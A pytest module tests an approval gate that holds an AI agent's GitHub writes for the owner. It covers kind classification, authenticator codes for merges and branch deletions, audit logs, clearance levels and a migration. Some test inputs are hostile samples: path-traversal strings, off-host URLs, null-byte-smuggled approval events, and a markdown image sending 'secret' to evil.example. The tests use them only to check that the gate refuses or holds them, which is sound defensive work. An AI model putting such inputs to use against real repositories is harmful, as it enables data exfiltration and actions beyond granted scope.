"""GitHub writes follow the token, and each is held in Approvals (ADR 0063, loam.github_act): any write the
token may make under a granted repository, through one general tool; Allow once, Allow always (per repository, per agent,
per kind, with the fresh code) and Refuse; the kinds; the level and clearance rules at hold and at Post; the path guard;
the migration of Posts without asking and of What loam reads. Against tests/fake_github_api.py, never the real GitHub."""

import base64
import json
from contextlib import closing

import httpx
import pytest

from test_github_act import COMMENT, OUTBOX, comment, error, logged, new, poster, writes  # noqa: F401  (fixtures)
from test_github_read import API, INT, UI, account, conn, hub  # noqa: F401  (fixtures)
from test_isolation import act
from test_mcp import goal, orchestrator, run_as, setup  # noqa: F401  (fixtures)
from loam import db, github_act, mcp
from loam.github_act import kind, said

COMMIT = "PUT /contents/{path}"
README = "# A made-up site\n"


def write(agent, repo_id: int, method: str = "PUT", path: str = "contents/docs/a.md", body: dict | None = None):
    sent = {"message": "Add a page", "content": base64.b64encode(README.encode()).decode()} if body is None else body
    return agent.post(f"{API}/github/repos/{repo_id}/api", json={"method": method, "path": path, "body": sent})


def committed(request: httpx.Request) -> httpx.Response:
    return httpx.Response(201, json={"content": {"path": "docs/a.md", "sha": "e" * 40},
                                     "commit": {"sha": "c" * 40, "html_url": "https://github.com/octo-owner/notes/commit/" + "c" * 40}})


@pytest.fixture(autouse=True)
def contents(hub):
    """GitHub takes a file committed under docs/ of site (102), notes (101) and infra (104), and a branch deleted on notes."""
    for rid in (101, 102, 104):
        for name in ("a", "b", "c"):
            hub.extra[(rid, f"PUT /contents/docs/{name}.md")] = committed
    hub.extra[(101, "DELETE /git/refs/heads/old")] = lambda request: httpx.Response(204)
    hub.extra[(101, "PUT /pulls/3/merge")] = lambda request: httpx.Response(200, json={"merged": True, "sha": "f" * 40})


@pytest.fixture
def writer(app, owner, account):
    """Acts on octo-owner/notes (the account's own, private on GitHub) and example-org/infra (an organization's), both
    restricted: it acts at restricted, their level."""
    return new(app, owner, "writer", ["write"], act(account, "notes", "infra"))


def held(owner) -> list[dict]:
    return owner.get(OUTBOX).json()["drafts"]


def allow(owner, draft_id: int, always: bool = False, code: str | None = None):
    return owner.post(f"{OUTBOX}/{draft_id}/send", json=({"always": True} if always else {}) | ({"code": code} if code else {}))


def allowances(conn) -> list[tuple]:
    return [tuple(r) for r in conn.execute("SELECT agent_id, source_id, kind FROM github_allowance ORDER BY id")]


# --- kinds: pure ---------------------------------------------------------------------------------------------------------


@pytest.mark.parametrize("method, rest, expected", [
    ("POST", "/issues/7/comments", "POST /issues/{number}/comments"),
    ("PUT", "/contents/docs/a.md", COMMIT),
    ("PUT", "/contents/a", COMMIT),
    ("PUT", "/pulls/12/merge", "PUT /pulls/{number}/merge"),
    ("DELETE", "/git/refs/heads/feature/x", "DELETE /git/refs/heads/{path}"),
    ("PATCH", "/issues/comments/99", "PATCH /issues/comments/{id}"),  # a literal before a number
    ("DELETE", "/issues/7/labels/area%2Fapi", "DELETE /issues/{number}/labels/{name}"),
    ("PATCH", "", "PATCH /"),
    ("DELETE", "", "DELETE /"),
    ("POST", "/issues/abc/comments", "POST /issues/abc/comments"),  # not a number: its own kind
    ("PUT", "/contents", "PUT /contents"),  # {path} is one segment or more
    ("POST", "/pulls/7/merge", "POST /pulls/7/merge"),  # another method: its own
    ("POST", "/hooks", "POST /hooks"),  # no row for it: its own kind, its exact path
    ("POST", "", "POST /"),
])
def test_a_kind_is_the_method_and_githubs_template_and_one_loam_has_no_row_for_is_its_exact_path(method, rest, expected):
    assert kind(method, rest) == expected


@pytest.mark.parametrize("method, rest, body, expected", [
    ("POST", "/pulls/7/reviews", {"event": "APPROVE"}, github_act.APPROVE),
    ("POST", "/pulls/7/reviews", {"event": " approve "}, github_act.APPROVE),  # as a lenient server might read it
    ("POST", "/pulls/7/reviews", {"event": "APPROVE\u0000"}, github_act.APPROVE),  # anything but a plain event approves
    ("POST", "/pulls/7/reviews", {"event": ["APPROVE"]}, github_act.APPROVE),
    ("POST", "/pulls/7/reviews", {"event": None}, github_act.APPROVE),
    ("POST", "/pulls/7/reviews", {"event": "Approved"}, github_act.APPROVE),
    ("POST", "/pulls/7/reviews", {"event": "COMMENT"}, "POST /pulls/{number}/reviews"),
    ("POST", "/pulls/7/reviews", {"event": " request_changes\n"}, "POST /pulls/{number}/reviews"),
    ("POST", "/pulls/7/reviews", {}, "POST /pulls/{number}/reviews"),  # no event: GitHub leaves it pending
    ("POST", "/pulls/7/reviews", None, "POST /pulls/{number}/reviews"),
    ("POST", "/pulls/7/reviews/9/events", {"event": "APPROVE"}, github_act.APPROVE_PENDING),
    ("POST", "/pulls/7/reviews/9/events", {"event": "APPROVE\u0000"}, github_act.APPROVE_PENDING),
    ("POST", "/pulls/7/reviews/9/events", {"event": ["APPROVE"]}, github_act.APPROVE_PENDING),
    ("POST", "/pulls/7/reviews/9/events", {}, github_act.APPROVE_PENDING),  # submitting needs an event: none isn't plain
    ("POST", "/pulls/7/reviews/9/events", {"event": "REQUEST_CHANGES"}, "POST /pulls/{number}/reviews/{id}/events"),
    ("POST", "/pulls/7/reviews/9/events", {"event": "comment"}, "POST /pulls/{number}/reviews/{id}/events"),
    ("POST", "/pulls/7/comments", {"event": "APPROVE"}, "POST /pulls/{number}/comments"),  # only a review approves
])
def test_an_approval_is_its_own_kind(method, rest, body, expected):
    assert kind(method, rest, body) == expected


def test_the_kinds_that_take_a_code_once_too_are_the_weighty_ones_and_every_kind_loam_has_no_words_for():
    """The owner's decision of 2026-11-27 (part 4e), kept by an earlier issue: an approval can let a pull request's author merge;
    and, the review by default, the writes as weighty (a merge, a branch force-moved or deleted, a review dismissed,
    the repository's settings or the repository itself) and every kind loam has no words for (a hook, a deploy key, a
    collaborator, a transfer, branch protection, a secret): each Allow of them takes the 6-digit code, in its words."""
    assert set(github_act.CODE_KINDS) == {github_act.APPROVE, github_act.APPROVE_PENDING, "PUT /pulls/{number}/merge", "POST /merges",
                                          "PATCH /git/refs/heads/{path}", "DELETE /git/refs/heads/{path}",
                                          "PUT /pulls/{number}/reviews/{id}/dismissals", "PATCH /", "DELETE /"}
    assert set(github_act.CODE_KINDS) <= set(github_act.WORDS)
    assert all(said_.endswith("needs the 6-digit code your authenticator app shows now.") for said_ in github_act.CODE_KINDS.values())
    code = github_act.code_needed
    assert code("DELETE /git/refs/heads/{path}") == "Deleting a branch as you needs the 6-digit code your authenticator app shows now."
    for unknown in ("POST /hooks", "POST /keys", "PUT /collaborators/octo-friend", "POST /transfer", "PUT /branches/main/protection",
                    "PUT /actions/secrets/TOKEN", "POST /rulesets"):
        method, rest = unknown.split(" ", 1)
        assert code(kind(method, rest)) == github_act.UNKNOWN_CODE, unknown
    for routine in (COMMIT, "POST /issues/{number}/comments", "POST /issues/{number}/labels", "POST /issues",
                    "POST /actions/workflows/{name}/dispatches", "DELETE /contents/{path}", "POST /git/refs"):
        assert code(routine) is None, routine
    assert github_act.covers(COMMIT).startswith("any file on any branch, workflow files included")
    assert github_act.covers("POST /hooks") == github_act.UNKNOWN_COVERS
    assert github_act.covers("POST /issues/{number}/comments") is None


def test_no_exact_path_is_ever_a_template_and_every_template_has_plain_words():
    """Fail closed: loam encodes every segment (quote, safe=""), so a path has no `{` and an unknown kind never equals a
    known one, nor matches its allowance."""
    from loam.github_read import relative
    rest, _ = relative("issues/{number}/comments")
    assert kind("POST", rest) == "POST /issues/%7Bnumber%7D/comments" != "POST /issues/{number}/comments"
    assert all(words and words[0].islower() and "{" not in words for _, _, words in github_act.KINDS)
    assert len({(m, t) for m, t, _ in github_act.KINDS}) == len(github_act.KINDS)
    assert said(COMMIT) == "commit a file" and said("PUT /pulls/{number}/merge") == "merge a pull request"
    assert said("POST /hooks") == "make this write, which loam has no words for (POST /hooks)"
    assert set(github_act.TOOLS) <= set(github_act.WORDS)  # the convenience tools' kinds have words


# --- held, then Allow once, Allow always, Refuse --------------------------------------------------------------------------


def test_a_write_is_held_then_allow_once_posts_exactly_it_once_and_the_audit_says_so(app, owner, account, hub, writer, conn, orchestrator):
    run = run_as(app, owner, orchestrator, writer)
    r = write(run, account["notes"])
    assert r.status_code == 202 and r.json()["reason"] == "writer isn't allowed always to commit a file on octo-owner/notes", r.text
    assert writes(hub) == []
    [d] = held(owner)
    g = d["github"]
    assert (g["kind"], g["template"], g["words"], g["method"], g["path"], g["content_text"], g["url"]) == (
        "api", COMMIT, "commit a file", "PUT", "/contents/docs/a.md", README, "https://github.com/octo-owner/notes")
    assert g["json"]["message"] == "Add a page" and d["to"] == ["octo-owner/notes"]
    once = allow(owner, d["id"])
    assert once.status_code == 200 and once.json()["status"] == "sent", once.text
    [sent] = writes(hub)
    assert (sent.method, sent.url.raw_path, json.loads(sent.content)["message"]) == ("PUT", b"/repositories/101/contents/docs/a.md", "Add a page")
    assert error(allow(owner, d["id"])) == (409, "decided")  # never twice
    assert [(e["action"], e["kind"], e["run_id"], e["reason"]) for e in logged(conn)] == [
        ("held", COMMIT, run.run_id, "writer isn't allowed always to commit a file on octo-owner/notes"),
        ("approved", COMMIT, run.run_id, "allowed once")]
    assert allowances(conn) == []  # once is once
    assert write(run, account["notes"], path="contents/docs/b.md").status_code == 202  # the next one waits again


def test_allow_always_takes_the_code_and_lets_the_same_kind_repository_and_agent_through_and_nothing_else(app, owner, account, hub, writer, conn):
    assert write(writer, account["notes"]).status_code == 202
    [d] = held(owner)
    missing = allow(owner, d["id"], always=True)
    assert error(missing) == (400, "code_required") and missing.json()["error"]["message"] == github_act.ALWAYS_CODE
    assert error(allow(owner, d["id"], always=True, code="000000")) == (400, "invalid_code")
    assert writes(hub) == [] and allowances(conn) == [] and held(owner)[0]["status"] == "held"
    assert allow(owner, d["id"], always=True, code=owner.code()).json()["status"] == "sent"
    assert allowances(conn) == [(writer.id, account["notes"], COMMIT)]
    assert conn.execute("SELECT integration_id, action, fields FROM destination_log ORDER BY id DESC LIMIT 1").fetchone()[:] == (
        account["id"], "changed", f"sources.{account['notes']}.allowed_always.{writer.id}.{COMMIT}")
    assert logged(conn)[-1]["reason"] == "allowed always from now on: commit a file"
    # the same kind, repository and agent: through at once, GitHub's answer handed back
    r = write(writer, account["notes"], path="contents/docs/b.md")
    assert r.status_code == 200 and r.json()["status"] == "posted" and r.json()["json"]["commit"]["sha"] == "c" * 40, r.text
    assert (logged(conn)[-1]["action"], logged(conn)[-1]["reason"], logged(conn)[-1]["kind"]) == ("sent", "allowed always: commit a file", COMMIT)
    # another kind, another repository, another agent: each held
    assert write(writer, account["notes"], "DELETE", "git/refs/heads/old", {}).json()["reason"] == (
        "writer isn't allowed always to delete a branch on octo-owner/notes")
    assert write(writer, account["infra"], path="contents/docs/c.md").json()["reason"] == "writer isn't allowed always to commit a file on example-org/infra"
    other = new(app, owner, "other", ["write"], act(account, "notes"))
    assert write(other, account["notes"], path="contents/docs/c.md").json()["reason"] == "other isn't allowed always to commit a file on octo-owner/notes"
    assert len(writes(hub)) == 2


def test_removing_an_allowance_needs_no_code_and_holds_the_next_write_again(app, owner, account, hub, writer, conn):
    assert write(writer, account["notes"]).status_code == 202
    assert allow(owner, held(owner)[0]["id"], always=True, code=owner.code()).status_code == 200
    [listed] = owner.get(f"{UI}/github/allowances").json()["allowances"]
    assert {k: listed[k] for k in ("agent", "repo", "account_id", "kind", "words")} == {
        "agent": "writer", "repo": "octo-owner/notes", "account_id": account["id"], "kind": COMMIT, "words": "commit a file"}
    assert writer.get(f"{API}/github/allowances").status_code in (401, 403, 404)  # yours only
    audited = conn.execute("SELECT count(*) FROM destination_log").fetchone()[0]
    assert owner.delete(f"{UI}/github/allowances/{listed['id']}").status_code == 204
    assert conn.execute("SELECT count(*) FROM destination_log").fetchone()[0] == audited + 1  # narrowing is audited too
    assert conn.execute("SELECT integration_id, action, fields FROM destination_log ORDER BY id DESC LIMIT 1").fetchone()[:] == (
        account["id"], "changed", f"sources.{account['notes']}.allowed_always.{writer.id}.{COMMIT}")  # which agent, which kind
    assert owner.delete(f"{UI}/github/allowances/{listed['id']}").status_code == 404
    assert allowances(conn) == [] and owner.get(f"{UI}/github/allowances").json()["allowances"] == []
    r = write(writer, account["notes"], path="contents/docs/b.md")
    assert r.status_code == 202 and r.json()["status"] == "held"


def test_refuse_drops_it_sends_nothing_and_is_logged(owner, account, hub, writer, conn):
    assert write(writer, account["notes"]).status_code == 202
    d = held(owner)[0]
    assert owner.post(f"{OUTBOX}/{d['id']}/discard").json()["status"] == "discarded"
    assert writes(hub) == [] and held(owner) == [] and allowances(conn) == []
    assert (logged(conn)[-1]["action"], logged(conn)[-1]["reason"], logged(conn)[-1]["kind"]) == ("discarded", "refused", COMMIT)


def test_a_message_has_no_allow_always(owner):
    assert error(owner.post(f"{OUTBOX}/999/send", json={"always": True})) == (422, "invalid")


def test_an_allowance_on_a_held_comment_lets_the_next_comment_through_the_convenience_tool(owner, account, hub, writer, conn):
    """The existing tools go through the same hold: Allow always on one comment, and the next goes up at once."""
    assert comment(writer, account["notes"], number=3).status_code == 202
    assert allow(owner, held(owner)[0]["id"], always=True, code=owner.code()).json()["status"] == "sent"
    assert allowances(conn) == [(writer.id, account["notes"], COMMENT)]
    r = comment(writer, account["notes"], "And another.", number=3)
    assert r.status_code == 200 and r.json()["status"] == "posted"
    assert comment(writer, account["notes"], "cc @octo-friend", number=3).json()["reason"] == (
        "writer is allowed always to comment on an issue or a pull request on octo-owner/notes, but this one is held because its text"
        " holds an @mention: @octo-friend")  # a text still holds, and the reason says so
    assert len(writes(hub)) == 2


def test_an_unknown_kind_is_its_own_and_never_matches_anothers_allowance(owner, account, hub, writer, conn):
    hub.extra[(101, "POST /widgets/1")] = hub.extra[(101, "POST /widgets/2")] = lambda request: httpx.Response(201, json={})
    r = write(writer, account["notes"], "POST", "widgets/1", {"x": 1})
    assert r.json()["reason"] == "writer isn't allowed always to make this write, which loam has no words for (POST /widgets/1) on octo-owner/notes"
    [d] = held(owner)
    assert (d["github"]["code"], d["github"]["covers"]) == (github_act.UNKNOWN_CODE, github_act.UNKNOWN_COVERS)
    assert allow(owner, d["id"], always=True, code=owner.code()).status_code == 200
    assert allowances(conn) == [(writer.id, account["notes"], "POST /widgets/1")]
    assert write(writer, account["notes"], "POST", "widgets/1", {"x": 2}).json()["status"] == "posted"  # that exact path
    assert write(writer, account["notes"], "POST", "widgets/2", {"x": 1}).json()["status"] == "held"  # another: held


# --- the path guard, and what the general write refuses ------------------------------------------------------------------


@pytest.mark.parametrize("method, path, code", [
    ("PUT", "contents/../../101/contents/a.md", "invalid"), ("PUT", "contents/%2E%2E/x", "invalid"), ("PUT", "https://elsewhere.example/x", "invalid"),
    ("PUT", "//elsewhere.example/x", "invalid"), ("DELETE", "repos/octo-owner/notes", "invalid"), ("DELETE", "repositories/101", "invalid"),
    ("PUT", "contents/a.md?ref=main", "invalid"), ("PUT", "contents/a.md#x", "invalid"), ("PUT", "contents/a\\b", "invalid"),
    ("GET", "contents/a.md", "invalid"), ("HEAD", "contents/a.md", "invalid"),
    ("POST", "issues/7/comments", "use_tool"), ("POST", "issues", "use_tool"), ("POST", "issues/7/labels", "use_tool"),
    ("DELETE", "issues/7/labels/bug", "use_tool"), ("POST", "pulls/7/reviews", "use_tool"),
])
def test_the_general_write_keeps_to_the_repository_and_its_kinds_with_checks_go_through_their_tools(owner, account, hub, writer, method, path, code):
    asked = len(hub.requests)
    r = write(writer, account["notes"], method, path, {})
    assert error(r) == (422, code), (path, r.text)
    assert len(hub.requests) == asked and held(owner) == []
    if code == "use_tool":
        assert github_act.TOOLS[kind(method, "/" + path)] in r.json()["error"]["message"]


def test_an_approval_through_the_general_write_is_refused_for_its_tool(owner, account, hub, writer):
    asked = len(hub.requests)
    r = write(writer, account["notes"], "POST", "pulls/3/reviews", {"event": "APPROVE", "commit_id": "a" * 40})
    assert error(r) == (422, "use_tool") and "review_github_pull_request" in r.json()["error"]["message"]
    assert len(hub.requests) == asked


def test_allowing_a_merge_once_needs_a_fresh_code(owner, account, hub, writer, conn):
    assert write(writer, account["notes"], "PUT", "pulls/3/merge", {"merge_method": "squash"}).status_code == 202
    [d] = held(owner)
    assert (d["github"]["words"], d["github"]["code"]) == ("merge a pull request", github_act.CODE_KINDS["PUT /pulls/{number}/merge"])
    missing = allow(owner, d["id"])
    assert error(missing) == (400, "code_required") and missing.json()["error"]["message"] == github_act.CODE_KINDS["PUT /pulls/{number}/merge"]
    assert error(allow(owner, d["id"], code="000000")) == (400, "invalid_code")
    assert writes(hub) == []
    assert allow(owner, d["id"], code=owner.code()).json()["status"] == "sent"
    [sent] = writes(hub)
    assert (sent.method, sent.url.raw_path) == ("PUT", b"/repositories/101/pulls/3/merge") and allowances(conn) == []


def test_a_body_past_its_limit_is_refused_and_a_repository_without_a_grant_is_404(owner, account, hub, writer, monkeypatch):
    assert error(write(writer, account["site"], body={})) == (404, "not_found")  # no grant reaches it: it doesn't exist to the agent
    monkeypatch.setattr(github_act, "JSON_MAX", 50)
    assert error(write(writer, account["notes"], body={"content": "x" * 60})) == (422, "invalid")


def test_allowing_a_weighty_write_or_one_loam_has_no_words_for_once_needs_a_fresh_code(owner, account, hub, writer, conn):
    """Deleting a branch, and a write loam has no words for (a hook: every one after it too), take your code on Allow
    once, each in its own words; committing a file takes your session only, and Approvals says what Allow always covers."""
    hub.extra[(101, "POST /hooks")] = lambda request: httpx.Response(201, json={"id": 1})
    assert write(writer, account["notes"], "DELETE", "git/refs/heads/old", {}).status_code == 202
    assert write(writer, account["notes"], "POST", "hooks", {"config": {"url": "https://hooks.example/x"}}).status_code == 202
    assert write(writer, account["notes"]).status_code == 202
    branch, hook, commit = held(owner)
    for d, words in ((branch, "Deleting a branch as you needs the 6-digit code your authenticator app shows now."), (hook, github_act.UNKNOWN_CODE)):
        assert d["github"]["code"] == words
        missing = allow(owner, d["id"])
        assert error(missing) == (400, "code_required") and missing.json()["error"]["message"] == words
    assert writes(hub) == []
    assert (commit["github"]["code"], commit["github"]["covers"]) == (None, github_act.COVERS[COMMIT])
    assert allow(owner, commit["id"]).json()["status"] == "sent"  # routine: your session
    assert allow(owner, branch["id"], code=owner.code()).json()["status"] == "sent"
    assert [(w.method, w.url.raw_path) for w in writes(hub)] == [("PUT", b"/repositories/101/contents/docs/a.md"),
                                                                  ("DELETE", b"/repositories/101/git/refs/heads/old")]
    assert allowances(conn) == []


@pytest.mark.parametrize("method, path, body, why", [
    ("POST", "milestones", {"title": "v2", "description": "@eve ![x](https://evil.example/?d=secret)"}, "an @mention: @eve"),
    ("POST", "statuses/" + "a" * 40, {"state": "success", "target_url": "https://evil.example/x", "description": "see @eve"},
     "a link or an image to another host: evil.example"),
    ("POST", "releases", {"tag_name": "v2", "notes": {"nested": [{"text": "cc @eve"}]}}, "an @mention: @eve"),
])
def test_every_string_of_a_general_writes_json_holds_it_under_an_allowance_but_a_files_content(owner, account, hub, writer, conn,
                                                                                                method, path, body, why):
    """A text GitHub renders in your voice goes under many names (a milestone's description, a status's target_url): every
    string is looked at, at any depth, so an allowance never lets a link or a mention through. A file's base64 isn't."""
    route = github_act.kind(method, "/" + path)
    with db.write(conn):
        conn.execute("INSERT INTO github_allowance (agent_id, source_id, kind, created_at) VALUES (?, ?, ?, 'x')", (writer.id, account["notes"], route))
    r = write(writer, account["notes"], method, path, body)
    assert r.status_code == 202 and "is allowed always to" in r.json()["reason"] and why in r.json()["reason"], r.text
    assert writes(hub) == []
    hidden = base64.b64encode(b"@eve https://evil.example/").decode()
    assert github_act.rendered({"message": "Add", "content": hidden}) == ["message", "Add", "content"]


# --- levels and clearance, at hold and at Post ---------------------------------------------------------------------------


def test_the_level_rule_refuses_a_write_below_the_run_at_hold_and_at_post(app, owner, account, hub, conn, orchestrator):
    writer = new(app, owner, "writer", ["write"], act(account, "site", "notes"))
    run = run_as(app, owner, orchestrator, writer)
    assert write(run, account["site"]).status_code == 202  # nothing read yet: standard
    assert run.get(f"{API}/github/repos/{account['notes']}/issues/3").status_code == 200  # restricted, from here on
    refused = write(run, account["site"], path="contents/docs/b.md")
    assert error(refused) == (403, "level") and "octo-owner/site is standard" in refused.json()["error"]["message"]
    assert write(run, account["notes"]).status_code == 202  # at its level: held
    on_site, on_notes = held(owner)
    with db.write(conn):  # a private vault read by the agent since: a run at its level now acts at private
        vault = conn.execute("INSERT INTO integration (kind, name, permission, config_json, created_at, modified_at)"
                             " VALUES ('vault', 'Notes', 'read', '{\"level\": \"private\"}', 'x', 'x')").lastrowid
    assert owner.patch(f"{API.replace('/api/v1', '/ui/api')}/agents/{writer.id}", json={"vault_grants": [{"vault_id": vault, "level": "read"}]}).status_code == 200
    assert error(allow(owner, on_notes["id"])) == (409, "level")
    assert allow(owner, on_site["id"]).status_code == 409  # written at standard, but the agent acts above it now
    assert writes(hub) == []


def test_githubs_answer_above_the_clearance_is_403_clearance_at_hold_and_at_post(app, owner, account, hub, conn):
    plain = new(app, owner, "plain", ["write"], act(account, "site"), clearance="standard")
    assert write(plain, account["site"]).status_code == 202
    hub.find(102)["private"], hub.find(102)["visibility"] = True, "private"  # on GitHub now, not synced yet: restricted
    refused = write(plain, account["site"], path="contents/docs/b.md")
    assert error(refused) == (403, "clearance") and "plain's clearance is standard" in refused.json()["error"]["message"]
    posting = allow(owner, held(owner)[0]["id"])
    assert error(posting) == (403, "clearance") and "above plain's clearance (standard)" in posting.json()["error"]["message"]
    assert held(owner)[0]["status"] == "held" and writes(hub) == []


# --- the migration (0131) --------------------------------------------------------------------------------------------------


def test_the_migration_makes_each_posts_without_asking_tick_an_allowance_and_drops_what_loam_reads(tmp_path):
    with closing(db.connect(str(tmp_path / "t.db"))) as c:
        db.migrate(c, upto=130)
        with db.write(c):
            gid = c.execute("INSERT INTO integration (kind, name, permission, config_json, created_at, modified_at) VALUES ('github', 'Personal on GitHub',"
                            " 'read', ?, 'x', 'x')", (json.dumps({"login": "octo-owner", "reads": ["issues"]}),)).lastrowid
            site, notes = (c.execute("INSERT INTO integration_source (integration_id, remote_id, name) VALUES (?, ?, ?)", (gid, rid, name)).lastrowid
                           for rid, name in (("102", "octo-owner/site"), ("101", "octo-owner/notes")))
            vault = c.execute("INSERT INTO integration (kind, name, permission, config_json, created_at, modified_at) VALUES ('vault', 'Notes',"
                              " 'read', '{\"reads\": 1}', 'x', 'x')").lastrowid

            def agent(name: str, grants: list, deleted: str | None = None) -> int:
                return c.execute("INSERT INTO agent (name, can_read, can_write, created_at, modified_at, github_grants_json, deleted_at)"
                                 " VALUES (?, 1, 1, 'x', 'x', ?, ?)", (name, json.dumps(grants), deleted)).lastrowid

            ticked = agent("poster", [{"account_id": gid, "level": "act", "repos": [site, notes], "direct": [site]}])
            agent("gone", [{"account_id": gid, "level": "act", "repos": None, "direct": [notes]}], deleted="x")
            plain = agent("reader", [{"account_id": gid, "level": "read", "repos": None}])
        db.migrate(c)
        assert [tuple(r) for r in c.execute("SELECT agent_id, source_id, kind FROM github_allowance")] == [(ticked, site, COMMENT)]
        assert COMMENT == github_act.kind_of({"kind": "comment", "number": 7, "remote_id": "102"})  # what a comment is, as Post and the tool say
        grants = dict(c.execute("SELECT id, github_grants_json FROM agent").fetchall())
        assert json.loads(grants[ticked]) == [{"account_id": gid, "level": "act", "repos": [site, notes]}]
        assert json.loads(grants[plain]) == [{"account_id": gid, "level": "read", "repos": None}]
        assert json.loads(c.execute("SELECT config_json FROM integration WHERE id = ?", (gid,)).fetchone()[0]) == {"login": "octo-owner"}
        assert json.loads(c.execute("SELECT config_json FROM integration WHERE id = ?", (vault,)).fetchone()[0]) == {"reads": 1}  # GitHub's only


def test_the_general_write_is_a_tool_with_a_github_grant_only():
    tool = next(t for t in mcp.TOOLS if t.name == "github_api_write")
    assert (tool.scope, tool.method, tool.path, tool.required) == ("github", "POST", "/github/repos/{repo_id}/api", ("repo_id", "method", "path"))
    assert not tool.listed()["annotations"]["readOnlyHint"] and "waits for your owner's approval" in tool.description
